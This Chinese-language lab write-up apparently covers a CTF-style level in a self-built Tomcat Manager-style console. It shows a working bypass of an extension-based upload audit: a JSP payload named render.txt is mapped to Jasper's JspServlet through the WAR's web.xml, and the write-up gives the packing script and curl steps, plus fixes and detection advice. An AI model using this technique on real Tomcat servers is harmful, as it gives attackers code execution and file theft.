# WriteUp · 21 Anvil Ops 自定义映射（Tomcat Manager 形态）

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Anvil Ops 运维中台 · 组件管理台（自建；按 Tomcat Manager 9.0.120 页面形态实现，见 §9） |
| 栈 | Java 17 + Servlet 3.1 + Tomcat 9（`tomcat:9.0-jdk17-temurin`），组件由容器 HostConfig autoDeploy 展开，组件自己的部署描述由 Tomcat 解析 |
| 容器端口 | 宿主 `127.0.0.1:18221` → 容器 `8080` |
| 镜像名 | `upload-labs-next/anvil-21:1` |
| flag 环境变量 | `PALA_FLAG` / `LAB_FLAG`，入口脚本写入 `/flag`，权限 444 |
| 演示账号 | `appdev` / `Anvil@2026`（许澄，组件开发） |
| 运行时目录 | 应用根目录 `$CATALINA_HOME/webapps`，隔离目录 `/opt/anvil/quarantine`，种子 `/opt/anvil/seed/report` |
| 验收断言 | 80 项（`checks/solve.sh`，七段：六段验收 + 清理） |

## 2. 环境与启动

```bash
docker compose -f systems/anvil-ops/levels/21-custom-mapping/docker/docker-compose.yaml build
LAB_PORT=18221 docker compose -f systems/anvil-ops/levels/21-custom-mapping/docker/docker-compose.yaml up -d
LAB_PORT=18221 bash systems/anvil-ops/levels/21-custom-mapping/checks/solve.sh
docker compose -f systems/anvil-ops/levels/21-custom-mapping/docker/docker-compose.yaml down -v
```

构建阶段：编译共享外壳 `shell/java` 与本关 `src/src/apps`，把 `src/web` 覆盖到 `webapps/ROOT`，复制 `shell/assets/manager.css`；Host 的 `backgroundProcessorDelay` 调到 1 秒；入口脚本每次启动清掉上一轮的 `webapps/apps#*`，再用 `jar` 把 `/opt/anvil/seed/report` 打成 `webapps/apps#report.war`。

## 3. 业务链路

1. `/manager/html/login` 登录 → `/manager/html`：Message 区、Manager 链接、组件表（路径/版本/状态/映射数/组件包/命令）、发布区、容器信息。
2. 发布区上传 WAR → 控制台先落临时文件做**包审计**（`Store.audit`），再把包放进应用根目录，容器 1 秒内展开。
3. 组件表里每个沙箱组件有"部署描述"入口 → `/manager/html/app?war=…`：显示路径、版本、包名、展开状态，并把组件自己的 `WEB-INF/web.xml` 解析成"URL 映射 → Servlet 名称 → Servlet 类"的映射表，附重载/卸载命令。
4. 示例组件 `/apps/report` 的部署描述声明了 `*.txt` → `org.apache.catalina.servlets.DefaultServlet`，所以它的 `LEGAL.txt` 按静态文件返回；这是"同一扩展名、不同映射、不同处理"的对照。

## 4. 相关源码

| 文件 | 行 | 说明 |
|---|---|---|
| `src/src/apps/Store.java` | 92–106 | `audit`：逐条读 ZIP 条目，拒绝 `/` 开头、含 `..`、以及 `.jsp/.jspx/.jspf` 后缀的条目 |
| `src/src/apps/UploadServlet.java` | 39–48 | 包名与命名空间校验（`/apps/<非空>`） |
| `src/src/apps/UploadServlet.java` | 50–62 | 落临时文件 → 审计 → 通过后放进应用根目录 |
| `src/src/apps/Store.java` | 155–186 | `mappings`：用 DOM 解析组件 `WEB-INF/web.xml`，输出 servlet-mapping 表 |
| `src/src/apps/AppServlet.java` | 33、44 | 组件详情页渲染映射表 |
| `src/src/apps/ActionServlet.java` | 重载/卸载 | 重载删展开目录让容器重新展开；卸载删包与目录 |
| `src/web/WEB-INF/web.xml` | 32–41 | 管理台路由；`EncodingFilter` 在 10–14 行，`Boot` 监听器在 18 行 |
| `docker/Dockerfile` | 12 | Host 扫描间隔 1 秒 |
| `docker/docker-entrypoint.sh` | 17–21 | 启动重置组件沙箱并用 `jar` 生成种子组件 |

## 5. 根因

沙箱的准入检查按**文件扩展名**判断"这是不是页面"：`Store.audit` 只拦 `.jsp/.jspx/.jspf`（第 101 行）。但一个 Web 应用能不能提供页面，不是由文件扩展名决定的，而是由它自己的**部署描述**决定：`WEB-INF/web.xml` 里的 `servlet-mapping` 可以把任意 `url-pattern` 指向 Jasper 的 `JspServlet`。容器按映射处理请求，控制台按扩展名审计包，两者判断的对象不同。

于是同一条链就成立了：

1. 把页面内容写进 `render.txt`（审计只看扩展名，放行）；
2. 在组件自己的 `WEB-INF/web.xml` 里声明 `org.apache.jasper.servlet.JspServlet` 并把 `*.txt` 映射到它；
3. 访问 `/apps/render/render.txt`，容器按映射编译执行，读到 `/flag`。

负对照正好把因果分开：同样的 `render.txt` 放进一个**没有映射**的组件里，访问得到的是文件原文（`<%@ page … %>` 原样输出），取不到目标内容；含 `.jsp` 的包在审计环节就被拒绝，根本不落地。

## 6. 复现步骤

### 6.1 正常业务

```bash
curl -sS -o /dev/null -w '%{http_code} %{redirect_url}\n' http://127.0.0.1:18221/manager/html
# 302 http://127.0.0.1:18221/manager/html/login

curl -sS -c cj -b cj -o /dev/null -w '%{http_code}\n' \
  -d 'username=appdev&password=Anvil@2026' http://127.0.0.1:18221/manager/html/login
# 302

curl -sS -b cj 'http://127.0.0.1:18221/manager/html/app?war=apps%23report.war' | grep -o 'org.apache.catalina.servlets.DefaultServlet'
# org.apache.catalina.servlets.DefaultServlet

curl -sS http://127.0.0.1:18221/apps/report/LEGAL.txt
# 本文件是组件沙箱里的静态文本附件，按部署描述的映射由容器默认静态处理。
```

组件表（`路径` 列）：`/`、`/apps/report`。示例组件的部署描述映射表：

| URL 映射 | Servlet 名称 | Servlet 类 |
|---|---|---|
| `*.txt` | `static` | `org.apache.catalina.servlets.DefaultServlet` |

### 6.2 反例

```bash
# 未登录发布：401
curl -sS -o /dev/null -w '%{http_code}\n' -F 'deployWar=@/tmp/apps#render.war' \
  http://127.0.0.1:18221/manager/html/upload
# 401

# 包内有页面文件：审计拒绝，组件不落地
curl -sS -b cj -o /tmp/blocked.html -w '%{http_code}\n' -F 'deployWar=@/tmp/apps#blocked.war' \
  http://127.0.0.1:18221/manager/html/upload
# 403   页面提示：组件包不得包含页面文件（.jsp/.jspx）：index.jsp
curl -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18221/apps/blocked/
# 404

# 同样的页面内容但组件没有映射：按静态文件返回原文，取不到目标内容
curl -sS http://127.0.0.1:18221/apps/plain/render.txt | head -1
# <%@ page contentType="text/html;charset=UTF-8" %><%@ page import="java.nio.file.*" %><%

# /apps/ 命名空间以外：403；包名带上级目录：400；根应用不可卸载：403
curl -sS -b cj -o /dev/null -w '%{http_code}\n' -F 'deployWar=@/tmp/apps#render.war;filename=render.war' \
  http://127.0.0.1:18221/manager/html/upload            # 403
curl -sS -b cj -o /dev/null -w '%{http_code}\n' -F 'deployWar=@/tmp/apps#render.war;filename=apps#..#x.war' \
  http://127.0.0.1:18221/manager/html/upload            # 400
curl -sS -b cj -o /dev/null -w '%{http_code}\n' -d 'war=ROOT.war' \
  http://127.0.0.1:18221/manager/html/undeploy          # 403

# 目标文件与组件部署描述都不可直接读取
curl -sS -b cj -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18221/flag                          # 404
curl -sS -b cj -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18221/apps/render/WEB-INF/web.xml    # 404
```

### 6.3 预期利用

1. 打一个"纯静态扩展名 + 自定义映射"的组件包（`checks/solve.sh` 的 `pack mapped` 生成同样的包）：

```bash
mkdir -p /tmp/r21/WEB-INF
cat > /tmp/r21/render.txt <<'JSP'
<%@ page contentType="text/html;charset=UTF-8" %><%@ page import="java.nio.file.*" %><%
  String v = new String(Files.readAllBytes(Paths.get("/flag")), "UTF-8").trim();
%>组件渲染输出：<%= v %>
JSP
cat > /tmp/r21/WEB-INF/web.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<web-app xmlns="http://xmlns.jcp.org/xml/ns/javaee" version="3.1">
  <servlet>
    <servlet-name>jsp</servlet-name>
    <servlet-class>org.apache.jasper.servlet.JspServlet</servlet-class>
    <load-on-startup>3</load-on-startup>
  </servlet>
  <servlet-mapping>
    <servlet-name>jsp</servlet-name>
    <url-pattern>*.txt</url-pattern>
  </servlet-mapping>
</web-app>
XML
python3 - /tmp/r21 '/tmp/apps#render.war' <<'PY'
import os, sys, zipfile
src, out = sys.argv[1], sys.argv[2]
with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
    for root, _, files in os.walk(src):
        for f in files:
            p = os.path.join(root, f)
            z.write(p, os.path.relpath(p, src))
PY
```

2. 以 `/apps/` 命名空间发布（包名 `apps#render.war` 推导出 `/apps/render`）：

```bash
curl -sS -b cj -o /dev/null -w '%{http_code} %{redirect_url}\n' \
  -F 'deployWar=@/tmp/apps#render.war' http://127.0.0.1:18221/manager/html/upload
# 302 http://127.0.0.1:18221/manager/html
```

3. 组件详情页会把组件自己声明的映射列出来，确认 `*.txt` 指向 `org.apache.jasper.servlet.JspServlet`：

```bash
curl -sS -b cj 'http://127.0.0.1:18221/manager/html/app?war=apps%23render.war' | grep -o 'org.apache.jasper.servlet.JspServlet'
# org.apache.jasper.servlet.JspServlet
```

4. 访问被映射的扩展名：

```bash
curl -sS http://127.0.0.1:18221/apps/render/render.txt
```

实际输出：

```
组件渲染输出：<注入的 flag>
```

## 7. flag 获取与验证

```
<注入的 flag>
```

出现在被映射扩展名的响应里（`GET /apps/render/render.txt`）。`checks/solve.sh` 第 [2] 段断言页面包含 `$FLAG`，第 [4] 段重载后再取一次，第 [6] 段重置后重新发布再取一次。

## 8. 修复建议

1. **审计按内容与声明，不按扩展名**：解析包里的 `WEB-INF/web.xml`，拒绝把容器自带的页面/脚本 Servlet（Jasper、CGI 等）映射到非页面扩展名；对未知 servlet 类与 `load-on-startup` 自注册做白名单。
2. **白名单优先于黑名单**：只允许已登记组件的固定映射集合，任何未登记映射直接拒绝发布。
3. **运行隔离**：沙箱应用独立进程/独立用户运行，目标文件不对该用户可读；不要与平台内部应用共用 JVM。
4. **发布物签名与可追溯**：组件包签名校验，发布记录绑定哈希；审计与部署由同一份解析结果驱动（不要一边按扩展名、一边按映射）。
5. **管理台权限**：重载/卸载属于线上操作，需要二次确认与审计；控制台对组件的可操作集合按账号显式收窄。

## 9. 与真实来源的差异声明

- **不是 Tomcat Manager 本身**：本关是自建的组件管理台（`apps.*` servlet），没有安装 Apache 的 `manager` 应用，也没有 Basic 认证与 `manager-gui` 角色。
- 页面形态按**实测**的 Tomcat Manager 9.0.120 页面复刻（金色分区条、表头、运行行底色、表格布局），原始 HTML/CSS/截图在 `docs/evidence/tomcat-manager.md` 与 `docs/evidence/assets/tomcat-manager/`。
- **机制是实测真实行为**：在同一个 Tomcat 9.0.120 上，`web.xml` 里重声明 `org.apache.jasper.servlet.JspServlet` 并把 `*.txt` 映射过去，访问 `.txt` 会按页面编译执行；同一份内容没有映射时按静态文件返回。两条都在本机实测（§6.2 负对照为证）。
- **包审计与 `/apps/` 命名空间规则是自建的**：真实 Tomcat 没有"组件沙箱"与包审计，这是为了让"扩展名策略挡不住映射"这一点可验证而加的业务规则。
- **没有 CVE 锚点**：参考材料是 xz.aliyun.com 的报告 52 与 Tomcat 官方 `web.xml`/`ContextListener` 文档，本关不声称复现任何 CVE。

## 10. 检测与防御视角

- 日志：`webapps` 下新组件跑起来后，`localhost.*.log` 里出现 Jasper 编译记录，而组件包审计记录显示"无页面文件"——两者的矛盾就是信号。
- 审计侧：把"包内扩展名分布"与"部署描述里的 url-pattern / servlet-class"交叉核对；出现容器自带 Servlet 类（Jasper、DefaultServlet 以外的内部类）映射到静态扩展名，直接告警。
- 防御层次：映射白名单 → 内容与声明审计 → 进程隔离 → 最小权限。只加扩展名黑名单（本关第 101 行那类检查）挡不住自定义映射。
